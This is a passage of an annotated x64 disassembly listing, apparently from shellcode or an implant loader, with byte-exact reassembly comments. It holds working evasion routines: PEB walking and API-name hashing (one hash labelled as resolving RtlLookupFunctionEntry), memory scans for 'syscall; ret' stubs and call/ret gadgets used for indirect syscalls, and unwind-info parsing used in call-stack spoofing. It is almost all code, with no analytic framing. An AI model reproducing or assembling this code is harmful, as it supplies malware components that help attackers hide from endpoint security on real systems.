00000f92: 83 f0 09                   xor eax, 9
00000f95: 8d 14 08                   lea edx, [rax + rcx]
00000f98: 89 d0                      mov eax, edx
00000f9a: c1 e0 0d                   shl eax, 0xd
00000f9d: 31 d0                      xor eax, edx
00000f9f: 89 c2                      mov edx, eax
00000fa1: c1 ea 13                   shr edx, 0x13
00000fa4: 01 d0                      add eax, edx
00000fa6: c3                         ret
00000fa7: 90                         nop
00000fa8: 90                         nop
00000fa9: 90                         nop
00000faa: 90                         nop
00000fab: 90                         nop
00000fac: 90                         nop
00000fad: 90                         nop
00000fae: 90                         nop
00000faf: 90                         nop
00000fb0: e9 db ff ff ff             jmp 0xf90   ; GAS-encoding override (exact bytes)
00000fb5: 90                         nop
00000fb6: 90                         nop
00000fb7: 90                         nop
00000fb8: 90                         nop
00000fb9: 90                         nop
00000fba: 90                         nop
00000fbb: 90                         nop
00000fbc: 90                         nop
00000fbd: 90                         nop
00000fbe: 90                         nop
00000fbf: 90                         nop
; --- API export resolver (PEB export directory walk, custom name hash) ---
00000fc0: 55                         push rbp
00000fc1: 48 89 e5                   mov rbp, rsp
00000fc4: 41 57                      push r15
00000fc6: 41 56                      push r14
00000fc8: 41 55                      push r13
00000fca: 41 54                      push r12
00000fcc: 4d 89 c4                   mov r12, r8
00000fcf: 57                         push rdi
00000fd0: 56                         push rsi
00000fd1: 89 d6                      mov esi, edx
00000fd3: 53                         push rbx
00000fd4: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
00000fd8: 48 83 ec 50                sub rsp, 0x50
00000fdc: 4d 63 68 3c                movsxd r13, dword ptr [r8 + 0x3c]
00000fe0: 48 89 4d 10                mov qword ptr [rbp + 0x10], rcx
00000fe4: 4b 8d 44 05 00             lea rax, [r13 + r8]
00000fe9: 45 31 ed                   xor r13d, r13d
00000fec: 8b 98 88 00 00 00          mov ebx, dword ptr [rax + 0x88]
00000ff2: 48 89 44 24 20             mov qword ptr [rsp + 0x20], rax
00000ff7: 4c 01 c3                   add rbx, r8
00000ffa: 8b 43 24                   mov eax, dword ptr [rbx + 0x24]
00000ffd: 8b 7b 20                   mov edi, dword ptr [rbx + 0x20]
00001000: 89 44 24 2c                mov dword ptr [rsp + 0x2c], eax
00001004: 8b 43 1c                   mov eax, dword ptr [rbx + 0x1c]
00001007: 4c 01 c7                   add rdi, r8
0000100a: 89 44 24 28                mov dword ptr [rsp + 0x28], eax
0000100e: 8b 43 18                   mov eax, dword ptr [rbx + 0x18]
00001011: 85 c0                      test eax, eax
00001013: 75 15                      jne 0x102a
00001015: eb 69                      jmp 0x1080
00001017: 66 0f 1f 84 00 00 00 00 00 nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001020: 41 83 c5 01                add r13d, 1
00001024: 44 39 6b 18                cmp dword ptr [rbx + 0x18], r13d
00001028: 76 56                      jbe 0x1080
0000102a: 45 89 ef                   mov r15d, r13d
0000102d: 42 8b 0c bf                mov ecx, dword ptr [rdi + r15*4]
00001031: 4e 8d 34 21                lea r14, [rcx + r12]
00001035: 4c 89 f1                   mov rcx, r14
00001038: e8 b3 0c 00 00             call 0x1cf0
0000103d: 39 f0                      cmp eax, esi
0000103f: 75 df                      jne 0x1020
00001041: 8b 4c 24 2c                mov ecx, dword ptr [rsp + 0x2c]
00001045: 4b 8d 04 7c                lea rax, [r12 + r15*2]
00001049: 8b 54 24 28                mov edx, dword ptr [rsp + 0x28]
0000104d: 48 8b 74 24 20             mov rsi, qword ptr [rsp + 0x20]
00001052: 0f b7 04 08                movzx eax, word ptr [rax + rcx]
00001056: 49 8d 04 84                lea rax, [r12 + rax*4]
0000105a: 8b 04 10                   mov eax, dword ptr [rax + rdx]
0000105d: 8b 96 88 00 00 00          mov edx, dword ptr [rsi + 0x88]
00001063: 39 d0                      cmp eax, edx
00001065: 76 0a                      jbe 0x1071
00001067: 03 96 8c 00 00 00          add edx, dword ptr [rsi + 0x8c]
0000106d: 39 d0                      cmp eax, edx
0000106f: 72 27                      jb 0x1098
00001071: 4c 01 e0                   add rax, r12
00001074: eb 0c                      jmp 0x1082
00001076: 66 2e 0f 1f 84 00 00 00 00 00 nop word ptr cs:[rax + rax]   ; GAS-encoding override (exact bytes)
00001080: 31 c0                      xor eax, eax
00001082: 48 8d 65 c8                lea rsp, [rbp - 0x38]
00001086: 5b                         pop rbx
00001087: 5e                         pop rsi
00001088: 5f                         pop rdi
00001089: 41 5c                      pop r12
0000108b: 41 5d                      pop r13
0000108d: 41 5e                      pop r14
0000108f: 41 5f                      pop r15
00001091: 5d                         pop rbp
00001092: c3                         ret
00001093: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001098: 4c 89 f1                   mov rcx, r14
0000109b: 4c 89 74 24 48             mov qword ptr [rsp + 0x48], r14
000010a0: 48 c7 44 24 38 00 00 00 00 mov qword ptr [rsp + 0x38], 0
000010a9: 48 c7 44 24 40 00 00 00 00 mov qword ptr [rsp + 0x40], 0
000010b2: e8 69 1f 00 00             call 0x3020
000010b7: 48 8d 54 24 40             lea rdx, [rsp + 0x40]
000010bc: 45 31 c0                   xor r8d, r8d
000010bf: 4c 89 e1                   mov rcx, r12
000010c2: 66 89 44 24 40             mov word ptr [rsp + 0x40], ax
000010c7: 83 c0 01                   add eax, 1
000010ca: 4c 8d 4c 24 38             lea r9, [rsp + 0x38]
000010cf: 66 89 44 24 42             mov word ptr [rsp + 0x42], ax
000010d4: 48 8b 45 10                mov rax, qword ptr [rbp + 0x10]
000010d8: ff 90 d8 00 00 00          call qword ptr [rax + 0xd8]
000010de: 48 8b 44 24 38             mov rax, qword ptr [rsp + 0x38]
000010e3: eb 9d                      jmp 0x1082
000010e5: 90                         nop
000010e6: 90                         nop
000010e7: 90                         nop
000010e8: 90                         nop
000010e9: 90                         nop
000010ea: 90                         nop
000010eb: 90                         nop
000010ec: 90                         nop
000010ed: 90                         nop
000010ee: 90                         nop
000010ef: 90                         nop
000010f0: 48 85 c9                   test rcx, rcx
000010f3: 74 7d                      je 0x1172
000010f5: 56                         push rsi
000010f6: 48 89 d6                   mov rsi, rdx
000010f9: 48 8d 81 00 10 00 00       lea rax, [rcx + 0x1000]
00001100: 53                         push rbx
00001101: 48 63 51 3c                movsxd rdx, dword ptr [rcx + 0x3c]
00001105: 44 8b 5c 0a 1c             mov r11d, dword ptr [rdx + rcx + 0x1c]
0000110a: 49 01 c3                   add r11, rax
0000110d: 4c 39 d8                   cmp rax, r11
00001110: 73 5b                      jae 0x116d
00001112: 0f b6 89 00 10 00 00       movzx ecx, byte ptr [rcx + 0x1000]
00001119: 0f b6 16                   movzx edx, byte ptr [rsi]
0000111c: eb 0c                      jmp 0x112a
0000111e: 66 90                      nop   ; GAS-encoding override (exact bytes)
00001120: 41 38 d2                   cmp r10b, dl
00001123: 74 33                      je 0x1158
00001125: 4c 39 d8                   cmp rax, r11
00001128: 73 43                      jae 0x116d
0000112a: 48 89 c3                   mov rbx, rax
0000112d: 48 83 c0 01                add rax, 1
00001131: 41 89 ca                   mov r10d, ecx
00001134: 0f b6 08                   movzx ecx, byte ptr [rax]
00001137: 41 83 f8 02                cmp r8d, 2
0000113b: 75 e3                      jne 0x1120
0000113d: 41 38 d2                   cmp r10b, dl
00001140: 75 e3                      jne 0x1125
00001142: 3a 4e 01                   cmp cl, byte ptr [rsi + 1]
00001145: 75 de                      jne 0x1125
00001147: 49 89 19                   mov qword ptr [r9], rbx
0000114a: b8 01 00 00 00             mov eax, 1
0000114f: 5b                         pop rbx
00001150: 5e                         pop rsi
00001151: c3                         ret
00001152: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001158: 3a 4e 01                   cmp cl, byte ptr [rsi + 1]
0000115b: 75 c8                      jne 0x1125
0000115d: 44 0f b6 56 02             movzx r10d, byte ptr [rsi + 2]
00001162: 44 38 50 01                cmp byte ptr [rax + 1], r10b
00001166: 74 df                      je 0x1147
00001168: 4c 39 d8                   cmp rax, r11
0000116b: 72 bd                      jb 0x112a
0000116d: 31 c0                      xor eax, eax
0000116f: 5b                         pop rbx
00001170: 5e                         pop rsi
00001171: c3                         ret
00001172: 31 c0                      xor eax, eax
00001174: c3                         ret
00001175: 90                         nop
00001176: 90                         nop
00001177: 90                         nop
00001178: 90                         nop
00001179: 90                         nop
0000117a: 90                         nop
0000117b: 90                         nop
0000117c: 90                         nop
0000117d: 90                         nop
0000117e: 90                         nop
0000117f: 90                         nop
; --- PEB module lookup by uppercase UTF-16LE module-name hash ---
00001180: 55                         push rbp
00001181: 48 89 e5                   mov rbp, rsp
00001184: 41 55                      push r13
00001186: 41 54                      push r12
00001188: 57                         push rdi
00001189: 56                         push rsi
0000118a: 53                         push rbx
0000118b: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
0000118f: 48 81 ec 90 00 00 00       sub rsp, 0x90
00001196: 65 48 8b 04 25 60 00 00 00 mov rax, qword ptr gs:[0x60]
0000119f: 48 8b 40 18                mov rax, qword ptr [rax + 0x18]
000011a3: 4c 8b 68 10                mov r13, qword ptr [rax + 0x10]
000011a7: 4d 85 ed                   test r13, r13
000011aa: 0f 84 10 01 00 00          je 0x12c0
000011b0: 48 89 ce                   mov rsi, rcx
000011b3: 89 d3                      mov ebx, edx
000011b5: 48 8d 7c 24 20             lea rdi, [rsp + 0x20]
000011ba: 45 89 c4                   mov r12d, r8d
000011bd: eb 1e                      jmp 0x11dd
000011bf: 90                         nop
000011c0: 4c 89 c1                   mov rcx, r8
000011c3: e8 08 0c 00 00             call 0x1dd0
000011c8: 39 d8                      cmp eax, ebx
000011ca: 0f 84 ff 00 00 00          je 0x12cf
000011d0: 4d 8b 6d 00                mov r13, qword ptr [r13]
000011d4: 4d 85 ed                   test r13, r13
000011d7: 0f 84 e3 00 00 00          je 0x12c0
000011dd: 49 83 7d 30 00             cmp qword ptr [r13 + 0x30], 0
000011e2: 0f 84 d8 00 00 00          je 0x12c0
000011e8: 4d 8b 45 60                mov r8, qword ptr [r13 + 0x60]
000011ec: 4d 85 c0                   test r8, r8
000011ef: 0f 84 cb 00 00 00          je 0x12c0
000011f5: 85 db                      test ebx, ebx
000011f7: 75 c7                      jne 0x11c0
000011f9: 45 0f b7 4d 58             movzx r9d, word ptr [r13 + 0x58]
000011fe: 48 c7 44 24 20 00 00 00 00 mov qword ptr [rsp + 0x20], 0
00001207: 48 c7 44 24 28 00 00 00 00 mov qword ptr [rsp + 0x28], 0
00001210: 48 c7 44 24 30 00 00 00 00 mov qword ptr [rsp + 0x30], 0
00001219: 48 c7 44 24 38 00 00 00 00 mov qword ptr [rsp + 0x38], 0
00001222: 48 c7 44 24 40 00 00 00 00 mov qword ptr [rsp + 0x40], 0
0000122b: 48 c7 44 24 48 00 00 00 00 mov qword ptr [rsp + 0x48], 0
00001234: 48 c7 44 24 50 00 00 00 00 mov qword ptr [rsp + 0x50], 0
0000123d: 48 c7 44 24 58 00 00 00 00 mov qword ptr [rsp + 0x58], 0
00001246: 48 c7 44 24 60 00 00 00 00 mov qword ptr [rsp + 0x60], 0
0000124f: 48 c7 44 24 68 00 00 00 00 mov qword ptr [rsp + 0x68], 0
00001258: 48 c7 44 24 70 00 00 00 00 mov qword ptr [rsp + 0x70], 0
00001261: 48 c7 44 24 78 00 00 00 00 mov qword ptr [rsp + 0x78], 0
0000126a: c7 84 24 80 00 00 00 00 00 00 00 mov dword ptr [rsp + 0x80], 0
00001275: 45 85 c9                   test r9d, r9d
00001278: 74 20                      je 0x129a
0000127a: 31 c9                      xor ecx, ecx
0000127c: 31 d2                      xor edx, edx
0000127e: 31 c0                      xor eax, eax
00001280: 48 63 d2                   movsxd rdx, edx
00001283: 83 c1 01                   add ecx, 1
00001286: 41 0f b6 14 10             movzx edx, byte ptr [r8 + rdx]
0000128b: 88 54 04 20                mov byte ptr [rsp + rax + 0x20], dl
0000128f: 0f b7 c1                   movzx eax, cx
00001292: 8d 14 00                   lea edx, [rax + rax]
00001295: 44 39 ca                   cmp edx, r9d
00001298: 7c e6                      jl 0x1280
0000129a: 48 89 fa                   mov rdx, rdi
0000129d: 48 89 f1                   mov rcx, rsi
000012a0: e8 eb 02 00 00             call 0x1590
000012a5: 85 c0                      test eax, eax
000012a7: 0f 84 23 ff ff ff          je 0x11d0
000012ad: 49 8b 45 30                mov rax, qword ptr [r13 + 0x30]
000012b1: 48 8d 65 d8                lea rsp, [rbp - 0x28]
000012b5: 5b                         pop rbx
000012b6: 5e                         pop rsi
000012b7: 5f                         pop rdi
000012b8: 41 5c                      pop r12
000012ba: 41 5d                      pop r13
000012bc: 5d                         pop rbp
000012bd: c3                         ret
000012be: 66 90                      nop   ; GAS-encoding override (exact bytes)
000012c0: 31 c0                      xor eax, eax
000012c2: 48 8d 65 d8                lea rsp, [rbp - 0x28]
000012c6: 5b                         pop rbx
000012c7: 5e                         pop rsi
000012c8: 5f                         pop rdi
000012c9: 41 5c                      pop r12
000012cb: 41 5d                      pop r13
000012cd: 5d                         pop rbp
000012ce: c3                         ret
000012cf: 45 85 e4                   test r12d, r12d
000012d2: 74 d9                      je 0x12ad
000012d4: 49 8b 45 50                mov rax, qword ptr [r13 + 0x50]
000012d8: eb e8                      jmp 0x12c2
000012da: 90                         nop
000012db: 90                         nop
000012dc: 90                         nop
000012dd: 90                         nop
000012de: 90                         nop
000012df: 90                         nop
000012e0: 65 48 8b 04 25 60 00 00 00 mov rax, qword ptr gs:[0x60]
000012e9: 48 8b 40 18                mov rax, qword ptr [rax + 0x18]
000012ed: eb 05                      jmp 0x12f4
000012ef: 90                         nop
000012f0: 48 83 e8 01                sub rax, 1
000012f4: 66 81 38 4d 5a             cmp word ptr [rax], 0x5a4d   ; literal "MZ"
000012f9: 75 f5                      jne 0x12f0
000012fb: 48 63 50 3c                movsxd rdx, dword ptr [rax + 0x3c]
000012ff: 48 8d 4a c0                lea rcx, [rdx - 0x40]
00001303: 48 81 f9 bf 03 00 00       cmp rcx, 0x3bf
0000130a: 77 e4                      ja 0x12f0
0000130c: 81 3c 10 50 45 00 00       cmp dword ptr [rax + rdx], 0x4550
00001313: 75 db                      jne 0x12f0
00001315: c3                         ret
00001316: 90                         nop
00001317: 90                         nop
00001318: 90                         nop
00001319: 90                         nop
0000131a: 90                         nop
0000131b: 90                         nop
0000131c: 90                         nop
0000131d: 90                         nop
0000131e: 90                         nop
0000131f: 90                         nop
00001320: 55                         push rbp
00001321: 49 89 ca                   mov r10, rcx
00001324: 57                         push rdi
00001325: 56                         push rsi
00001326: 53                         push rbx
00001327: 48 89 d3                   mov rbx, rdx
0000132a: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001330: 45 8b 52 08                mov r10d, dword ptr [r10 + 8]
00001334: 49 01 da                   add r10, rbx
00001337: 41 0f b6 3a                movzx edi, byte ptr [r10]
0000133b: 41 0f b6 52 02             movzx edx, byte ptr [r10 + 2]
00001340: 40 c0 ef 03                shr dil, 3
00001344: 48 89 d5                   mov rbp, rdx
00001347: 83 e7 04                   and edi, 4
0000134a: 85 d2                      test edx, edx
0000134c: 0f 84 be 00 00 00          je 0x1410
00001352: 45 31 db                   xor r11d, r11d
00001355: 31 c9                      xor ecx, ecx
00001357: eb 12                      jmp 0x136b
00001359: 0f 1f 80 00 00 00 00       nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00001360: 41 83 c3 08                add r11d, 8
00001364: 44 89 c9                   mov ecx, r9d
00001367: 39 ca                      cmp edx, ecx
00001369: 76 28                      jbe 0x1393
0000136b: 89 c8                      mov eax, ecx
0000136d: 44 8d 49 01                lea r9d, [rcx + 1]
00001371: 41 0f b6 44 42 05          movzx eax, byte ptr [r10 + rax*2 + 5]
00001377: 41 89 c0                   mov r8d, eax
0000137a: 41 c0 e8 04                shr r8b, 4
0000137e: 45 0f b6 c0                movzx r8d, r8b
00001382: 83 e0 0f                   and eax, 0xf
00001385: 74 d9                      je 0x1360
00001387: 83 f8 04                   cmp eax, 4
0000138a: 75 24                      jne 0x13b0
0000138c: 83 c1 02                   add ecx, 2
0000138f: 39 ca                      cmp edx, ecx
00001391: 77 d8                      ja 0x136b
00001393: 40 84 ff                   test dil, dil
00001396: 74 66                      je 0x13fe
00001398: 48 8d 4c 2d 04             lea rcx, [rbp + rbp + 4]
0000139d: 40 f6 c5 01                test bpl, 1
000013a1: 74 08                      je 0x13ab
000013a3: 83 c2 01                   add edx, 1
000013a6: 48 8d 4c 12 04             lea rcx, [rdx + rdx + 4]
000013ab: 49 01 ca                   add r10, rcx
000013ae: eb 80                      jmp 0x1330
000013b0: 83 f8 02                   cmp eax, 2
000013b3: 75 0a                      jne 0x13bf
000013b5: 47 8d 5c c3 08             lea r11d, [r11 + r8*8 + 8]
000013ba: 44 89 c9                   mov ecx, r9d
000013bd: eb a8                      jmp 0x1367
000013bf: 83 f8 01                   cmp eax, 1
000013c2: 75 f6                      jne 0x13ba
000013c4: 44 89 c8                   mov eax, r9d
000013c7: 41 0f b7 74 42 04          movzx esi, word ptr [r10 + rax*2 + 4]
000013cd: 45 85 c0                   test r8d, r8d
000013d0: 75 16                      jne 0x13e8
000013d2: 8d 04 f5 00 00 00 00       lea eax, [rsi*8]
000013d9: 41 01 c3                   add r11d, eax
000013dc: 41 8d 49 01                lea ecx, [r9 + 1]
000013e0: eb 85                      jmp 0x1367
000013e2: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000013e8: 8d 41 02                   lea eax, [rcx + 2]
000013eb: 49 89 c1                   mov r9, rax
000013ee: 41 0f b7 44 42 04          movzx eax, word ptr [r10 + rax*2 + 4]
000013f4: c1 e0 10                   shl eax, 0x10
000013f7: 01 f0                      add eax, esi
000013f9: eb de                      jmp 0x13d9
000013fb: 45 31 db                   xor r11d, r11d
000013fe: 5b                         pop rbx
000013ff: 44 89 d8                   mov eax, r11d
00001402: 5e                         pop rsi
00001403: 5f                         pop rdi
00001404: 5d                         pop rbp
00001405: c3                         ret
00001406: 66 2e 0f 1f 84 00 00 00 00 00 nop word ptr cs:[rax + rax]   ; GAS-encoding override (exact bytes)
00001410: 40 84 ff                   test dil, dil
00001413: 74 e6                      je 0x13fb
00001415: b9 04 00 00 00             mov ecx, 4
0000141a: eb 8f                      jmp 0x13ab
0000141c: 90                         nop
0000141d: 90                         nop
0000141e: 90                         nop
0000141f: 90                         nop
00001420: 44 0f b6 01                movzx r8d, byte ptr [rcx]
00001424: 41 81 f8 cc 00 00 00       cmp r8d, 0xcc
0000142b: 74 53                      je 0x1480
0000142d: 41 81 f8 c3 00 00 00       cmp r8d, 0xc3
00001434: 75 1f                      jne 0x1455
00001436: eb 48                      jmp 0x1480
00001438: 0f 1f 84 00 00 00 00 00    nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001440: 48 83 c1 01                add rcx, 1
00001444: 3d c3 00 00 00             cmp eax, 0xc3
00001449: 74 35                      je 0x1480
0000144b: 3d cc 00 00 00             cmp eax, 0xcc
00001450: 74 2e                      je 0x1480
00001452: 41 89 c0                   mov r8d, eax
00001455: 41 81 f8 e8 00 00 00       cmp r8d, 0xe8
0000145c: 74 2a                      je 0x1488
0000145e: 0f b6 41 01                movzx eax, byte ptr [rcx + 1]
00001462: 89 c2                      mov edx, eax
00001464: 41 81 f8 ff 00 00 00       cmp r8d, 0xff
0000146b: 75 d3                      jne 0x1440
0000146d: 3c 15                      cmp al, 0x15
0000146f: 74 1c                      je 0x148d
00001471: 83 e2 fd                   and edx, 0xfffffffd
00001474: 80 fa d0                   cmp dl, 0xd0
00001477: 75 c7                      jne 0x1440
00001479: 48 8d 41 02                lea rax, [rcx + 2]
0000147d: c3                         ret
0000147e: 66 90                      nop   ; GAS-encoding override (exact bytes)
00001480: 31 c0                      xor eax, eax
00001482: c3                         ret
00001483: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001488: 48 8d 41 05                lea rax, [rcx + 5]
0000148c: c3                         ret
0000148d: 48 8d 41 06                lea rax, [rcx + 6]
00001491: c3                         ret
00001492: 90                         nop
00001493: 90                         nop
00001494: 90                         nop
00001495: 90                         nop
00001496: 90                         nop
00001497: 90                         nop
00001498: 90                         nop
00001499: 90                         nop
0000149a: 90                         nop
0000149b: 90                         nop
0000149c: 90                         nop
0000149d: 90                         nop
0000149e: 90                         nop
0000149f: 90                         nop
000014a0: 48 8d 41 14                lea rax, [rcx + 0x14]
000014a4: eb 13                      jmp 0x14b9
000014a6: 66 2e 0f 1f 84 00 00 00 00 00 nop word ptr cs:[rax + rax]   ; GAS-encoding override (exact bytes)
000014b0: 48 83 c1 01                add rcx, 1
000014b4: 48 39 c8                   cmp rax, rcx
000014b7: 74 17                      je 0x14d0
000014b9: 80 39 0f                   cmp byte ptr [rcx], 0xf
000014bc: 75 f2                      jne 0x14b0
000014be: 80 79 01 05                cmp byte ptr [rcx + 1], 5
000014c2: 75 ec                      jne 0x14b0
000014c4: 80 79 02 c3                cmp byte ptr [rcx + 2], 0xc3
000014c8: 75 e6                      jne 0x14b0
000014ca: 48 89 c8                   mov rax, rcx
000014cd: c3                         ret
000014ce: 66 90                      nop   ; GAS-encoding override (exact bytes)
000014d0: 31 c0                      xor eax, eax
000014d2: c3                         ret
000014d3: 90                         nop
000014d4: 90                         nop
000014d5: 90                         nop
000014d6: 90                         nop
000014d7: 90                         nop
000014d8: 90                         nop
000014d9: 90                         nop
000014da: 90                         nop
000014db: 90                         nop
000014dc: 90                         nop
000014dd: 90                         nop
000014de: 90                         nop
000014df: 90                         nop
000014e0: 65 48 8b 04 25 00 01 00 00 mov rax, qword ptr gs:[0x100]
000014e9: 48 85 c0                   test rax, rax
000014ec: 0f 95 c0                   setne al
000014ef: 0f b6 c0                   movzx eax, al
000014f2: c3                         ret
000014f3: 90                         nop
000014f4: 90                         nop
000014f5: 90                         nop
000014f6: 90                         nop
000014f7: 90                         nop
000014f8: 90                         nop
000014f9: 90                         nop
000014fa: 90                         nop
000014fb: 90                         nop
000014fc: 90                         nop
000014fd: 90                         nop
000014fe: 90                         nop
000014ff: 90                         nop
00001500: 48 85 d2                   test rdx, rdx
00001503: 74 0b                      je 0x1510
00001505: e9 16 00 00 00             jmp 0x1520   ; GAS-encoding override (exact bytes)
0000150a: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001510: 31 c0                      xor eax, eax
00001512: c3                         ret
00001513: 90                         nop
00001514: 90                         nop
00001515: 90                         nop
00001516: 90                         nop
00001517: 90                         nop
00001518: 90                         nop
00001519: 90                         nop
0000151a: 90                         nop
0000151b: 90                         nop
0000151c: 90                         nop
0000151d: 90                         nop
0000151e: 90                         nop
0000151f: 90                         nop
00001520: 41 54                      push r12
00001522: 49 89 d4                   mov r12, rdx
00001525: 53                         push rbx
00001526: 48 83 ec 38                sub rsp, 0x38
0000152a: 48 8b 81 e8 00 00 00       mov rax, qword ptr [rcx + 0xe8]
00001531: 48 85 c0                   test rax, rax
00001534: 74 3a                      je 0x1570
00001536: 4c 89 e1                   mov rcx, r12
00001539: 48 8d 54 24 28             lea rdx, [rsp + 0x28]
0000153e: 45 31 c0                   xor r8d, r8d
00001541: 48 c7 44 24 28 00 00 00 00 mov qword ptr [rsp + 0x28], 0
0000154a: ff d0                      call rax
0000154c: 48 89 c1                   mov rcx, rax
0000154f: 31 c0                      xor eax, eax
00001551: 48 85 c9                   test rcx, rcx
00001554: 74 0a                      je 0x1560
00001556: 48 8b 54 24 28             mov rdx, qword ptr [rsp + 0x28]
0000155b: e8 c0 fd ff ff             call 0x1320
00001560: 48 83 c4 38                add rsp, 0x38
00001564: 5b                         pop rbx
00001565: 41 5c                      pop r12
00001567: c3                         ret
00001568: 0f 1f 84 00 00 00 00 00    nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001570: 4c 8b 01                   mov r8, qword ptr [rcx]
00001573: ba 57 ba 75 57             mov edx, 0x5775ba57   ; API hash 0x5775ba57 -> RtlLookupFunctionEntry
00001578: 48 89 cb                   mov rbx, rcx
0000157b: e8 40 fa ff ff             call 0xfc0
00001580: 48 89 83 e8 00 00 00       mov qword ptr [rbx + 0xe8], rax
00001587: eb ad                      jmp 0x1536
00001589: 90                         nop
0000158a: 90                         nop
0000158b: 90                         nop
0000158c: 90                         nop
0000158d: 90                         nop
0000158e: 90                         nop
0000158f: 90                         nop
00001590: 48 85 c9                   test rcx, rcx
00001593: 0f 84 e7 01 00 00          je 0x1780
00001599: 48 85 d2                   test rdx, rdx
0000159c: 0f 84 de 01 00 00          je 0x1780
000015a2: 55                         push rbp
000015a3: 45 31 c9                   xor r9d, r9d
000015a6: 48 89 e5                   mov rbp, rsp
000015a9: 57                         push rdi
000015aa: 56                         push rsi
000015ab: 53                         push rbx
000015ac: 48 83 e4 f0                and rsp, 0xfffffffffffffff0
000015b0: 48 81 ec e0 00 00 00       sub rsp, 0xe0
000015b7: 0f b6 01                   movzx eax, byte ptr [rcx]
000015ba: 84 c0                      test al, al
000015bc: 0f 84 ce 01 00 00          je 0x1790
000015c2: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000015c8: 49 83 c1 01                add r9, 1
000015cc: 42 80 3c 09 00             cmp byte ptr [rcx + r9], 0
000015d1: 75 f5                      jne 0x15c8
000015d3: 44 0f b6 02                movzx r8d, byte ptr [rdx]
000015d7: 49 63 f1                   movsxd rsi, r9d
000015da: 45 84 c0                   test r8b, r8b
000015dd: 0f 84 cd 01 00 00          je 0x17b0
000015e3: 45 31 c9                   xor r9d, r9d
000015e6: 66 2e 0f 1f 84 00 00 00 00 00 nop word ptr cs:[rax + rax]   ; GAS-encoding override (exact bytes)
000015f0: 49 83 c1 01                add r9, 1
000015f4: 42 80 3c 0a 00             cmp byte ptr [rdx + r9], 0
000015f9: 75 f5                      jne 0x15f0
000015fb: 45 89 ca                   mov r10d, r9d
000015fe: 49 89 e3                   mov r11, rsp
00001601: 85 f6                      test esi, esi
00001603: 7e 2a                      jle 0x162f
00001605: 45 31 c9                   xor r9d, r9d
00001608: 49 89 e3                   mov r11, rsp
0000160b: eb 08                      jmp 0x1615
0000160d: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00001610: 42 0f b6 04 09             movzx eax, byte ptr [rcx + r9]
00001615: 8d 78 bf                   lea edi, [rax - 0x41]
00001618: 8d 58 20                   lea ebx, [rax + 0x20]
0000161b: 40 80 ff 1a                cmp dil, 0x1a
0000161f: 0f 42 c3                   cmovb eax, ebx
00001622: 43 88 04 0b                mov byte ptr [r11 + r9], al
00001626: 49 83 c1 01                add r9, 1
0000162a: 44 39 ce                   cmp esi, r9d
0000162d: 7f e1                      jg 0x1610
0000162f: 45 85 d2                   test r10d, r10d
00001632: 0f 8e 88 01 00 00          jle 0x17c0
00001638: 41 8d 7a ff                lea edi, [r10 - 1]
0000163c: 31 c0                      xor eax, eax
0000163e: 48 8d 5c 24 70             lea rbx, [rsp + 0x70]
00001643: eb 0c                      jmp 0x1651
00001645: 0f 1f 00                   nop dword ptr [rax]   ; GAS-encoding override (exact bytes)
00001648: 44 0f b6 44 02 01          movzx r8d, byte ptr [rdx + rax + 1]
0000164e: 48 89 c8                   mov rax, rcx
00001651: 45 8d 48 bf                lea r9d, [r8 - 0x41]
00001655: 41 8d 48 20                lea ecx, [r8 + 0x20]
00001659: 41 80 f9 1a                cmp r9b, 0x1a
0000165d: 44 0f 42 c1                cmovb r8d, ecx
00001661: 48 8d 48 01                lea rcx, [rax + 1]
00001665: 44 88 04 03                mov byte ptr [rbx + rax], r8b
00001669: 48 39 c7                   cmp rdi, rax
0000166c: 75 da                      jne 0x1648
0000166e: 4d 63 ca                   movsxd r9, r10d
00001671: c6 04 34 00                mov byte ptr [rsp + rsi], 0
00001675: 48 89 d9                   mov rcx, rbx
00001678: 4c 89 da                   mov rdx, r11
0000167b: 42 c6 44 0c 70 00          mov byte ptr [rsp + r9 + 0x70], 0
00001681: eb 0e                      jmp 0x1691
00001683: 0f 1f 44 00 00             nop dword ptr [rax + rax]   ; GAS-encoding override (exact bytes)
00001688: 44 38 c0                   cmp al, r8b
0000168b: 0f 85 cf 00 00 00          jne 0x1760
00001691: 0f b6 02                   movzx eax, byte ptr [rdx]
00001694: 48 83 c2 01                add rdx, 1
00001698: 48 83 c1 01                add rcx, 1
0000169c: 44 0f b6 41 ff             movzx r8d, byte ptr [rcx - 1]
000016a1: 84 c0                      test al, al
000016a3: 75 e3                      jne 0x1688
000016a5: 41 0f b6 c0                movzx eax, r8b
000016a9: f7 d8                      neg eax
000016ab: 41 b9 01 00 00 00          mov r9d, 1
000016b1: 85 c0                      test eax, eax
000016b3: 74 5d                      je 0x1712
000016b5: 44 0f b6 44 24 70          movzx r8d, byte ptr [rsp + 0x70]
000016bb: 45 84 c0                   test r8b, r8b
000016be: 74 52                      je 0x1712
000016c0: 44 0f b6 14 24             movzx r10d, byte ptr [rsp]
000016c5: 45 84 d2                   test r10b, r10b
000016c8: 74 48                      je 0x1712
000016ca: 44 89 d0                   mov eax, r10d
000016cd: 4d 89 d9                   mov r9, r11
000016d0: eb 13                      jmp 0x16e5
000016d2: 66 0f 1f 44 00 00          nop word ptr [rax + rax]   ; GAS-encoding override (exact bytes)
000016d8: 41 0f b6 41 01             movzx eax, byte ptr [r9 + 1]
000016dd: 49 83 c1 01                add r9, 1
000016e1: 84 c0                      test al, al
000016e3: 74 49                      je 0x172e
000016e5: 41 38 c0                   cmp r8b, al
000016e8: 75 ee                      jne 0x16d8
000016ea: 4c 89 c8                   mov rax, r9
000016ed: 44 89 c1                   mov ecx, r8d
